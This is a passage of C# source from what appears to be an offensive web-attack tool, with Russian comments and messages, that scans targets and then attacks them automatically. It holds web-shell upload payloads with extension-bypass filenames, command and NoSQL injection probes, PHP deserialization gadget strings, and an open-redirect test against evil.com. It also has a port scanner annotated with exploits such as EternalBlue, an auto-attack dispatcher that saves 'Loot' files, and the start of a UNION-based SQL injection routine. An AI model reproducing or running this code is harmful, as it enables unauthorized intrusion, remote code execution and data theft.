                                Description = "Time-based Blind NoSQL инъекция",
                                Payload = "{\"$where\":\"sleep(2000)\"}"
                            };
                            
                            lock (lockObj)
                            {
                                vulns.Add(vuln);
                                OnVulnFound?.Invoke(vuln);
                            }
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        private async Task<List<Vulnerability>> ScanBlindOpenRedirect(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                tasks.Add(Task.Run(async () =>
                {
                    try
                    {
                        var testUrl = page + "?redirect=http://evil.com";
                        var response = await _httpClient.GetAsync(testUrl, token);
                        
                        if (response.StatusCode == HttpStatusCode.Redirect && 
                            response.Headers.Location?.Host == "evil.com")
                        {
                            var vuln = new Vulnerability
                            {
                                Type = "Open Redirect",
                                Url = page,
                                Parameter = "redirect",
                                Severity = "Medium",
                                Description = "Open Redirect уязвимость",
                                Payload = "http://evil.com"
                            };
                            
                            lock (lockObj)
                            {
                                vulns.Add(vuln);
                                OnVulnFound?.Invoke(vuln);
                            }
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        private async Task<List<Vulnerability>> ScanBlindCommand(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                tasks.Add(Task.Run(async () =>
                {
                    var startTime = DateTime.Now;
                    try
                    {
                        var testUrl = page + "?cmd=; sleep 5";
                        await _httpClient.GetAsync(testUrl, token);
                        var endTime = DateTime.Now;
                        
                        if ((endTime - startTime).TotalSeconds > 4)
                        {
                            var vuln = new Vulnerability
                            {
                                Type = "Blind Command Injection",
                                Url = page,
                                Parameter = "cmd",
                                Severity = "Critical",
                                Description = "Time-based Blind Command Injection",
                                Payload = "; sleep 5"
                            };
                            
                            lock (lockObj)
                            {
                                vulns.Add(vuln);
                                OnVulnFound?.Invoke(vuln);
                            }
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== BLIND XXE СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanBlindXXE(List<string> pages, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            
            foreach (var page in pages.Where(p => p.Contains(".xml") || p.Contains("xml") || p.Contains("soap")))
            {
                var vuln = new Vulnerability
                {
                    Type = "Blind XXE",
                    Url = page,
                    Parameter = "XML Input",
                    Severity = "Medium",
                    Description = "Потенциальная Blind XXE - требует OOB проверки",
                    Payload = "Out-of-band XXE"
                };
                
                vulns.Add(vuln);
                OnVulnFound?.Invoke(vuln);
            }
            
            return vulns;
        }

        // ==================== DESERIALIZATION СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanDeserialization(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "O:8:\"stdClass\":0:{}",
                "a:1:{i:0;O:8:\"stdClass\":0:{}}",
                "O:14:\"PHPObjectInjection\":1:{s:5:\"data\";s:7:\"exploit\";}",
                "O:8:\"PDO\":0:{}",
                "C:11:\"ArrayObject\":0:{}",
                "O:10:\"SimpleXMLElement\":2:{s:1:\"a\";s:2:\"b\";}",
                "O:29:\"Illuminate\\Support\\MessageBag\":1:{s:11:\"\0*\0messages\";a:1:{i:0;s:1:\"a\";}}",
                "O:18:\"Symfony\\Component\\HttpFoundation\\FileBag\":1:{s:4:\"bags\";a:1:{i:0;s:1:\"a\";}}",
                "O:31:\"GuzzleHttp\\Cookie\\FileCookieJar\":2:{s:7:\"cookies\";a:1:{i:0;O:27:\"GuzzleHttp\\Cookie\\SetCookie\":1:{s:4:\"data\";a:1:{s:4:\"name\";s:3:\"xxx\";}}}s:9:\"filename\";s:8:\"test.txt\";}",
                "O:18:\"Doctrine\\Common\\Cache\\ApcuCache\":1:{s:5:\"id\";s:6:\"exploit\";}",
                "O:19:\"Doctrine\\Common\\Cache\\ArrayCache\":1:{s:7:\"data\";a:1:{i:0;O:8:\"stdClass\":0:{}}}",
                "O:24:\"Doctrine\\Common\\Cache\\ChainCache\":1:{s:7:\"caches\";a:1:{i:0;O:8:\"stdClass\":0:{}}}",
                "O:16:\"Predis\\Client\":1:{s:4:\"test\";s:6:\"exploit\";}",
                "O:24:\"Monolog\\Handler\\BufferHandler\":1:{s:7:\"handler\";O:23:\"Monolog\\Handler\\GroupHandler\":1:{s:5:\"group\";a:1:{i:0;O:8:\"stdClass\":0:{}}}}"
            };

            var errorPatterns = new[]
            {
                "unserialize",
                "Object of class",
                "could not be converted",
                "__wakeup",
                "__destruct",
                "Fatal error",
                "Uncaught Exception"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "data", "serialized", "obj", "input", "param", "json", "xml" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                foreach (var error in errorPatterns)
                                {
                                    if (content.Contains(error, StringComparison.OrdinalIgnoreCase))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "Insecure Deserialization",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "Critical",
                                            Description = $"Ошибка десериализации: {error}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== FILE UPLOAD СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanFileUpload(string baseUrl, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var uploadUrls = new[] 
            { 
                "/upload", "/uploads", "/file-upload", "/api/upload", "/admin/upload",
                "/upload.php", "/upload.aspx", "/upload.jsp", "/uploadImage", "/uploadFile",
                "/uploader", "/uploadHandler", "/fileUpload", "/uploadFile.php", "/uploadFile.aspx",
                "/upload.php5", "/upload.phtml", "/uploadImage.php", "/upload_image", "/file_upload",
                "/media/upload", "/files/upload", "/assets/upload", "/content/upload", "/images/upload",
                "/profile/upload", "/avatar/upload", "/photo/upload", "/gallery/upload", "/document/upload",
                "/upload/", "/uploads/", "/files/", "/media/", "/assets/"
            };

            var bypassPayloads = new[]
            {
                new { Name = "test.txt", Content = "test" },
                new { Name = "shell.php", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.php.jpg", Content = "GIF89a<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.phtml", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = ".htaccess", Content = "AddType application/x-httpd-php .jpg" },
                new { Name = "shell.php5", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.php7", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.php.jpg.php", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.php%00.jpg", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.asp", Content = "<% Execute(Request(\"cmd\")) %>" },
                new { Name = "shell.aspx", Content = "<%@ Page Language=\"C#\" %><% System.Diagnostics.Process.Start(Request[\"cmd\"]); %>" },
                new { Name = "shell.jsp", Content = "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>" },
                new { Name = "shell.php;.jpg", Content = "<?php system($_GET['cmd']); ?>" },
                new { Name = "shell.php..jpg", Content = "<?php system($_GET['cmd']); ?>" }
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var path in uploadUrls)
            {
                foreach (var payload in bypassPayloads)
                {
                    if (token.IsCancellationRequested) break;
                    
                    tasks.Add(Task.Run(async () =>
                    {
                        try
                        {
                            var testUrl = baseUrl + path;
                            
                            using (var content = new MultipartFormDataContent())
                            {
                                var fileContent = new ByteArrayContent(Encoding.UTF8.GetBytes(payload.Content));
                                content.Add(fileContent, "file", payload.Name);
                                
                                var response = await _httpClient.PostAsync(testUrl, content, token);
                                
                                if (response.IsSuccessStatusCode)
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "File Upload",
                                        Url = testUrl,
                                        Parameter = "file",
                                        Severity = "High",
                                        Description = $"Возможна загрузка {payload.Name}",
                                        Payload = payload.Content
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                        }
                        catch { }
                    }, token));
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== PORT SCANNER ====================
        private async Task<List<Vulnerability>> ScanAllPorts(string url, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var host = new Uri(url).Host;
            
            var ports = new Dictionary<int, (string Service, string Vuln, string Severity)>
            {
                [20] = ("FTP-data", "FTP data port", "Low"),
                [21] = ("FTP", "FTP - анонимный доступ, брутфорс", "High"),
                [22] = ("SSH", "SSH - брутфорс, слабые ключи", "Medium"),
                [23] = ("Telnet", "Telnet - нешифрованный трафик", "Critical"),
                [25] = ("SMTP", "SMTP - открытый релей, спам", "Medium"),
                [53] = ("DNS", "DNS - возможен DNS poisoning", "Medium"),
                [80] = ("HTTP", "HTTP - веб-уязвимости", "Medium"),
                [110] = ("POP3", "POP3 - нешифрованный трафик", "Low"),
                [111] = ("RPC", "RPC - уязвимости RPC", "High"),
                [135] = ("RPC", "RPC - уязвимости RPC", "High"),
                [137] = ("NetBIOS", "NetBIOS - информация о системе", "Medium"),
                [139] = ("NetBIOS", "NetBIOS - информация о системе", "Medium"),
                [143] = ("IMAP", "IMAP - нешифрованный трафик", "Low"),
                [161] = ("SNMP", "SNMP - публичные community строки", "High"),
                [389] = ("LDAP", "LDAP - инъекции, доступ к данным", "High"),
                [443] = ("HTTPS", "HTTPS - веб-уязвимости", "Medium"),
                [445] = ("SMB", "SMB - EternalBlue (MS17-010), DoublePulsar", "Critical"),
                [465] = ("SMTPS", "SMTPS - возможен спам", "Low"),
                [500] = ("ISAKMP", "ISAKMP - возможен VPN fingerprint", "Low"),
                [513] = ("Rlogin", "Rlogin - устаревший протокол", "Medium"),
                [514] = ("Syslog", "Syslog - утечка логов", "Low"),
                [520] = ("RIP", "RIP - возможна маршрутизация", "Low"),
                [523] = ("IDB", "IDB - IBM Database", "Medium"),
                [548] = ("AFP", "AFP - Apple Filing", "Medium"),
                [554] = ("RTSP", "RTSP - уязвимости потоков", "Low"),
                [587] = ("SMTP", "SMTP - возможен спам", "Low"),
                [631] = ("IPP", "IPP - печать", "Low"),
                [636] = ("LDAPS", "LDAPS - инъекции", "High"),
                [873] = ("Rsync", "Rsync - доступ к файлам", "High"),
                [902] = ("VMware", "VMware - уязвимости", "Medium"),
                [993] = ("IMAPS", "IMAPS - уязвимости", "Low"),
                [995] = ("POP3S", "POP3S - уязвимости", "Low"),
                [1080] = ("SOCKS", "SOCKS - прокси", "Medium"),
                [1099] = ("RMI", "RMI - Java RMI", "High"),
                [1433] = ("MSSQL", "MSSQL - слабые пароли", "Critical"),
                [1434] = ("MSSQL", "MSSQL - информация", "Medium"),
                [1521] = ("Oracle", "Oracle - TNS listener", "Critical"),
                [1723] = ("PPTP", "PPTP - уязвимости VPN", "Medium"),
                [1883] = ("MQTT", "MQTT - IoT протокол", "Medium"),
                [2049] = ("NFS", "NFS - шары без прав", "High"),
                [2082] = ("cPanel", "cPanel - панель управления", "Medium"),
                [2083] = ("cPanel", "cPanel SSL", "Medium"),
                [2181] = ("ZooKeeper", "ZooKeeper - конфигурации", "High"),
                [2375] = ("Docker", "Docker - удаленный API", "Critical"),
                [2376] = ("Docker", "Docker SSL", "High"),
                [3128] = ("Squid", "Squid - открытый прокси", "Medium"),
                [3306] = ("MySQL", "MySQL - слабые пароли", "Critical"),
                [3389] = ("RDP", "RDP - BlueKeep (CVE-2019-0708)", "Critical"),
                [3690] = ("SVN", "SVN - доступ к коду", "High"),
                [4000] = ("Jenkins", "Jenkins - удаленное выполнение", "Critical"),
                [4040] = ("Jenkins", "Jenkins - панель", "Medium"),
                [4489] = ("RDP", "RDP - BlueKeep", "Critical"),
                [4500] = ("IPsec", "IPsec - VPN", "Low"),
                [4848] = ("GlassFish", "GlassFish - панель", "Medium"),
                [5000] = ("Docker", "Docker Registry", "High"),
                [5001] = ("Docker", "Docker Registry SSL", "High"),
                [5007] = ("IBM", "IBM DB2", "Medium"),
                [5432] = ("PostgreSQL", "PostgreSQL - слабые пароли", "Critical"),
                [5555] = ("Android", "Android ADB", "High"),
                [5601] = ("Kibana", "Kibana - утечка данных", "High"),
                [5672] = ("RabbitMQ", "RabbitMQ - очереди", "Medium"),
                [5800] = ("VNC", "VNC - доступ", "High"),
                [5900] = ("VNC", "VNC - без пароля", "Critical"),
                [5901] = ("VNC", "VNC - доступ", "High"),
                [5984] = ("CouchDB", "CouchDB - базы данных", "High"),
                [6000] = ("X11", "X11 - перехват экрана", "High"),
                [6082] = ("Varnish", "Varnish - кэш", "Low"),
                [6379] = ("Redis", "Redis - без пароля", "Critical"),
                [6666] = ("IRC", "IRC - чаты", "Low"),
                [6667] = ("IRC", "IRC - чаты", "Low"),
                [6881] = ("BitTorrent", "BitTorrent - P2P", "Low"),
                [6969] = ("BitTorrent", "BitTorrent трекер", "Low"),
                [7001] = ("WebLogic", "WebLogic - панель", "Critical"),
                [7002] = ("WebLogic", "WebLogic SSL", "High"),
                [7077] = ("Jenkins", "Jenkins - удаленное выполнение", "High"),
                [8000] = ("HTTP", "HTTP-Alt", "Medium"),
                [8005] = ("Tomcat", "Tomcat - shutdown", "High"),
                [8008] = ("HTTP", "HTTP-Alt", "Medium"),
                [8009] = ("AJP", "AJP - Tomcat AJP", "High"),
                [8080] = ("HTTP-Alt", "HTTP-Alt - веб-уязвимости", "Medium"),
                [8081] = ("HTTP-Alt", "HTTP-Alt - веб-уязвимости", "Medium"),
                [8082] = ("HTTP-Alt", "HTTP-Alt - веб-уязвимости", "Medium"),
                [8083] = ("HTTP-Alt", "HTTP-Alt - веб-уязвимости", "Medium"),
                [8084] = ("HTTP-Alt", "HTTP-Alt - веб-уязвимости", "Medium"),
                [8085] = ("HTTP-Alt", "HTTP-Alt - веб-уязвимости", "Medium"),
                [8086] = ("InfluxDB", "InfluxDB - база данных", "High"),
                [8087] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [8088] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [8089] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [8090] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [8091] = ("Couchbase", "Couchbase - БД", "High"),
                [8092] = ("Couchbase", "Couchbase - БД", "High"),
                [8140] = ("Puppet", "Puppet - управление", "Medium"),
                [8181] = ("GlassFish", "GlassFish - панель", "Medium"),
                [8200] = ("Vault", "Vault - ключи", "Critical"),
                [8222] = ("VMware", "VMware - управление", "Medium"),
                [8300] = ("Consul", "Consul - кластер", "High"),
                [8301] = ("Consul", "Consul - кластер", "High"),
                [8400] = ("Consul", "Consul - кластер", "High"),
                [8443] = ("HTTPS-Alt", "HTTPS-Alt - веб-уязвимости", "Medium"),
                [8500] = ("Consul", "Consul UI", "High"),
                [8600] = ("Consul", "Consul DNS", "Low"),
                [8649] = ("Ganglia", "Ganglia - мониторинг", "Low"),
                [8888] = ("Jupyter", "Jupyter - notebooks", "High"),
                [8983] = ("Solr", "Solr - поиск", "High"),
                [8990] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [9000] = ("Portainer", "Portainer - Docker UI", "Critical"),
                [9001] = ("Tor", "Tor - прокси", "Medium"),
                [9042] = ("Cassandra", "Cassandra - БД", "High"),
                [9090] = ("Prometheus", "Prometheus - метрики", "High"),
                [9092] = ("Kafka", "Kafka - очереди", "Medium"),
                [9100] = ("JetDirect", "JetDirect - печать", "Low"),
                [9110] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [9200] = ("Elasticsearch", "Elasticsearch - утечка", "Critical"),
                [9300] = ("Elasticsearch", "Elasticsearch - кластер", "High"),
                [9418] = ("Git", "Git - доступ к репозиториям", "High"),
                [9999] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [10000] = ("Webmin", "Webmin - панель", "High"),
                [10001] = ("SCP", "SCP - конфиги", "Low"),
                [11211] = ("Memcached", "Memcached - кэш", "High"),
                [11214] = ("Memcached", "Memcached - кэш", "High"),
                [15672] = ("RabbitMQ", "RabbitMQ UI", "High"),
                [16010] = ("HBase", "HBase - БД", "High"),
                [16020] = ("HBase", "HBase - БД", "High"),
                [17000] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [18080] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [18180] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [18280] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [19000] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [19150] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [19200] = ("Elasticsearch", "Elasticsearch - утечка", "Critical"),
                [19638] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [20000] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [22000] = ("SSH", "SSH - альтернативный", "Medium"),
                [22222] = ("SSH", "SSH - альтернативный", "Medium"),
                [23023] = ("SSH", "SSH - альтернативный", "Medium"),
                [25565] = ("Minecraft", "Minecraft - сервер", "Medium"),
                [27017] = ("MongoDB", "MongoDB - без пароля", "Critical"),
                [27018] = ("MongoDB", "MongoDB - реплика", "High"),
                [27019] = ("MongoDB", "MongoDB - реплика", "High"),
                [28017] = ("MongoDB", "MongoDB UI", "High"),
                [29017] = ("MongoDB", "MongoDB - альтернативный", "High"),
                [30000] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [32768] = ("RPC", "RPC - динамический", "Medium"),
                [32769] = ("RPC", "RPC - динамический", "Medium"),
                [49152] = ("RPC", "RPC - динамический", "Medium"),
                [49153] = ("RPC", "RPC - динамический", "Medium"),
                [49154] = ("RPC", "RPC - динамический", "Medium"),
                [49155] = ("RPC", "RPC - динамический", "Medium"),
                [49156] = ("RPC", "RPC - динамический", "Medium"),
                [49157] = ("RPC", "RPC - динамический", "Medium"),
                [50000] = ("SAP", "SAP - бизнес-системы", "Critical"),
                [50001] = ("SAP", "SAP - бизнес-системы", "High"),
                [50002] = ("SAP", "SAP - бизнес-системы", "High"),
                [50003] = ("SAP", "SAP - бизнес-системы", "High"),
                [50004] = ("SAP", "SAP - бизнес-системы", "High"),
                [50005] = ("SAP", "SAP - бизнес-системы", "High"),
                [50006] = ("SAP", "SAP - бизнес-системы", "High"),
                [50007] = ("SAP", "SAP - бизнес-системы", "High"),
                [50008] = ("SAP", "SAP - бизнес-системы", "High"),
                [50009] = ("SAP", "SAP - бизнес-системы", "High"),
                [50010] = ("SAP", "SAP - бизнес-системы", "High"),
                [50020] = ("SAP", "SAP - бизнес-системы", "High"),
                [50030] = ("SAP", "SAP - бизнес-системы", "High"),
                [50040] = ("SAP", "SAP - бизнес-системы", "High"),
                [50050] = ("SAP", "SAP - бизнес-системы", "High"),
                [55555] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [60000] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [60001] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [60020] = ("HTTP-Alt", "HTTP-Alt", "Medium"),
                [61616] = ("ActiveMQ", "ActiveMQ - очереди", "High"),
                [61617] = ("ActiveMQ", "ActiveMQ - очереди", "High"),
                [61618] = ("ActiveMQ", "ActiveMQ - очереди", "High"),
                [61619] = ("ActiveMQ", "ActiveMQ - очереди", "High"),
                [61620] = ("ActiveMQ", "ActiveMQ - очереди", "High"),
                [65535] = ("Unknown", "Последний порт", "Low")
            };

            var tasks = new List<Task>();
            var lockObj = new object();
            
            foreach (var port in ports.Keys)
            {
                if (token.IsCancellationRequested) break;
                
                tasks.Add(Task.Run(async () =>
                {
                    try
                    {
                        using (var client = new TcpClient())
                        {
                            var connectTask = client.ConnectAsync(host, port);
                            if (await Task.WhenAny(connectTask, Task.Delay(200, token)) == connectTask && client.Connected)
                            {
                                var info = ports[port];
                                var vuln = new Vulnerability
                                {
                                    Type = "Open Port",
                                    Url = $"{host}:{port}",
                                    Parameter = info.Service,
                                    Severity = info.Severity,
                                    Description = info.Vuln,
                                    Payload = $"Port {port} open"
                                };
                                
                                lock (lockObj)
                                {
                                    vulns.Add(vuln);
                                    OnVulnFound?.Invoke(vuln);
                                }
                            }
                        }
                    }
                    catch { }
                }, token));
                
                if (tasks.Count >= 100)
                {
                    await Task.WhenAll(tasks);
                    tasks.Clear();
                }
            }
            
            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== SECURITY HEADERS СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanHeaders(string baseUrl, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            
            try
            {
                var response = await _httpClient.GetAsync(baseUrl, token);
                var headers = response.Headers;
                
                if (!headers.Contains("X-Frame-Options"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "X-Frame-Options",
                        Severity = "Medium",
                        Description = "Clickjacking unprotected",
                        Payload = "Add: X-Frame-Options: DENY"
                    });
                }
                
                if (!headers.Contains("X-Content-Type-Options"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "X-Content-Type-Options",
                        Severity = "Low",
                        Description = "MIME sniffing possible",
                        Payload = "Add: X-Content-Type-Options: nosniff"
                    });
                }
                
                if (!headers.Contains("Content-Security-Policy"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "CSP",
                        Severity = "High",
                        Description = "No CSP",
                        Payload = "Add: Content-Security-Policy: default-src 'self'"
                    });
                }
                
                if (!headers.Contains("X-XSS-Protection"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "X-XSS-Protection",
                        Severity = "Low",
                        Description = "XSS filter disabled",
                        Payload = "Add: X-XSS-Protection: 1; mode=block"
                    });
                }
                
                if (!headers.Contains("Referrer-Policy"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "Referrer-Policy",
                        Severity = "Low",
                        Description = "Referrer leakage possible",
                        Payload = "Add: Referrer-Policy: strict-origin-when-cross-origin"
                    });
                }
                
                if (!headers.Contains("Permissions-Policy"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "Permissions-Policy",
                        Severity = "Low",
                        Description = "Feature policy missing",
                        Payload = "Add: Permissions-Policy: geolocation=()"
                    });
                }
                
                if (baseUrl.StartsWith("https") && !headers.Contains("Strict-Transport-Security"))
                {
                    vulns.Add(new Vulnerability
                    {
                        Type = "Missing Header",
                        Url = baseUrl,
                        Parameter = "HSTS",
                        Severity = "High",
                        Description = "No HSTS on HTTPS",
                        Payload = "Add: Strict-Transport-Security: max-age=31536000"
                    });
                }
                
                if (headers.Contains("Server"))
                {
                    var server = headers.GetValues("Server").FirstOrDefault();
                    vulns.Add(new Vulnerability
                    {
                        Type = "Information Disclosure",
                        Url = baseUrl,
                        Parameter = "Server",
                        Severity = "Low",
                        Description = $"Server version: {server}",
                        Payload = "Remove Server header"
                    });
                }
                
                if (headers.Contains("X-Powered-By"))
                {
                    var powered = headers.GetValues("X-Powered-By").FirstOrDefault();
                    vulns.Add(new Vulnerability
                    {
                        Type = "Information Disclosure",
                        Url = baseUrl,
                        Parameter = "X-Powered-By",
                        Severity = "Low",
                        Description = $"Tech stack: {powered}",
                        Payload = "Remove X-Powered-By"
                    });
                }

                foreach (var vuln in vulns)
                {
                    OnVulnFound?.Invoke(vuln);
                }
            }
            catch { }
            
            return vulns;
        }

        // ==================== АВТОАТАКА ====================
        public async Task<bool> AutoAttackAsync(Vulnerability vuln, string targetUrl)
        {
            TotalAttacks++;
            OnAttackProgress?.Invoke($"\n⚔️ АТАКА {TotalAttacks}: {vuln.Type} на {vuln.Url}");
            
            try
            {
                bool result = false;
                
                switch (vuln.Type)
                {
                    // ===== SQL INJECTION АТАКИ =====
                    case "SQL Injection":
                    case "SQL Injection (Error Based)":
                    case "SQL Injection (Time Based)":
                    case "SQL Injection (Boolean Based)":
                    case "Blind SQL Injection":
                        OnAttackProgress?.Invoke($"💾 АТАКУЕМ SQL НА {vuln.Url}");
                        result = await AttackSQLInjection(vuln);
                        break;

                    // ===== XSS АТАКИ =====
                    case "XSS":
                    case "XSS in Form":
                        OnAttackProgress?.Invoke($"🎯 XSS АТАКА НА {vuln.Url}");
                        result = await AttackXSS(vuln);
                        break;

                    // ===== LFI АТАКИ =====
                    case "LFI":
                    case "LFI with PHP Filter":
                        OnAttackProgress?.Invoke($"📁 LFI АТАКА НА {vuln.Url}");
                        result = await AttackLFI(vuln);
                        break;

                    // ===== RFI АТАКИ =====
                    case "RFI":
                        OnAttackProgress?.Invoke($"🌐 RFI АТАКА НА {vuln.Url}");
                        result = await AttackRFI(vuln);
                        break;

                    // ===== SSRF АТАКИ =====
                    case "SSRF":
                        OnAttackProgress?.Invoke($"🔄 SSRF АТАКА НА {vuln.Url}");
                        result = await AttackSSRF(vuln);
                        break;

                    // ===== COMMAND INJECTION АТАКИ =====
                    case "Command Injection":
                    case "Command Injection (Time Based)":
                    case "Blind Command Injection":
                        OnAttackProgress?.Invoke($"⌨️ COMMAND INJECTION НА {vuln.Url}");
                        result = await AttackCommandInjection(vuln);
                        break;

                    // ===== FILE UPLOAD АТАКИ =====
                    case "File Upload":
                        OnAttackProgress?.Invoke($"📤 FILE UPLOAD НА {vuln.Url}");
                        result = await AttackFileUpload(vuln);
                        break;

                    // ===== OPEN PORT АТАКИ =====
                    case "Open Port":
                        OnAttackProgress?.Invoke($"🔌 АТАКА НА ПОРТ {vuln.Url}");
                        result = await AttackOpenPort(vuln);
                        break;

                    // ===== XXE АТАКИ =====
                    case "XXE":
                    case "Blind XXE":
                        OnAttackProgress?.Invoke($"📄 XXE АТАКА НА {vuln.Url}");
                        result = await AttackXXE(vuln);
                        break;

                    // ===== SSTI АТАКИ =====
                    case "SSTI":
                        OnAttackProgress?.Invoke($"📝 SSTI АТАКА НА {vuln.Url}");
                        result = await AttackSSTI(vuln);
                        break;

                    // ===== CRLF АТАКИ =====
                    case "CRLF Injection":
                        OnAttackProgress?.Invoke($"↩️ CRLF АТАКА НА {vuln.Url}");
                        result = await AttackCRLF(vuln);
                        break;

                    // ===== DESERIALIZATION АТАКИ =====
                    case "Insecure Deserialization":
                        OnAttackProgress?.Invoke($"📦 DESERIALIZATION АТАКА НА {vuln.Url}");
                        result = await AttackDeserialization(vuln);
                        break;

                    // ===== LDAP АТАКИ =====
                    case "LDAP Injection":
                    case "Blind LDAP":
                        OnAttackProgress?.Invoke($"👥 LDAP АТАКА НА {vuln.Url}");
                        result = await AttackLDAP(vuln);
                        break;
                    // ===== XPATH АТАКИ =====
                    case "XPath Injection":
                    case "Blind XPath":
                        OnAttackProgress?.Invoke($"🔍 XPATH АТАКА НА {vuln.Url}");
                        result = await AttackXPath(vuln);
                        break;

                    // ===== NOSQL АТАКИ =====
                    case "NoSQL Injection":
                    case "Blind NoSQL":
                        OnAttackProgress?.Invoke($"🍃 NOSQL АТАКА НА {vuln.Url}");
                        result = await AttackNoSQL(vuln);
                        break;

                    // ===== OPEN REDIRECT АТАКИ =====
                    case "Open Redirect":
                    case "Open Redirect (JavaScript)":
                    case "Blind Open Redirect":
                        OnAttackProgress?.Invoke($"↪️ OPEN REDIRECT АТАКА НА {vuln.Url}");
                        result = await AttackOpenRedirect(vuln);
                        break;

                    default:
                        OnAttackProgress?.Invoke($"❌ Неподдерживаемый тип атаки: {vuln.Type}");
                        result = false;
                        break;
                }
                
                if (result)
                {
                    SuccessfulAttacks++;
                    OnAttackProgress?.Invoke($"✅ АТАКА УСПЕШНА!");
                    
                    // Сохраняем результат
                    var lootPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Attacks", 
                        $"{vuln.Type}_{DateTime.Now:yyyyMMddHHmmss}.txt");
                    Directory.CreateDirectory(Path.GetDirectoryName(lootPath));
                    File.AppendAllText(lootPath, 
                        $"Time: {DateTime.Now}\nTarget: {vuln.Url}\nType: {vuln.Type}\nPayload: {vuln.Payload}\n\n");
                }
                else
                {
                    OnAttackProgress?.Invoke($"❌ АТАКА НЕ УДАЛАСЬ");
                }
                
                return result;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ ОШИБКА АТАКИ: {ex.Message}");
                return false;
            }
        }

        // ==================== SQL INJECTION АТАКА ====================
        private async Task<bool> AttackSQLInjection(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"🔍 Тестируем SQL инъекцию на {vuln.Url}");
                
                var results = new List<string>();
                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                
                // 1. Получаем версию БД
                var versionPayload = "' UNION SELECT @@version,null--";
                var versionUrl = baseUrl.Contains("?") 
                    ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(versionPayload)
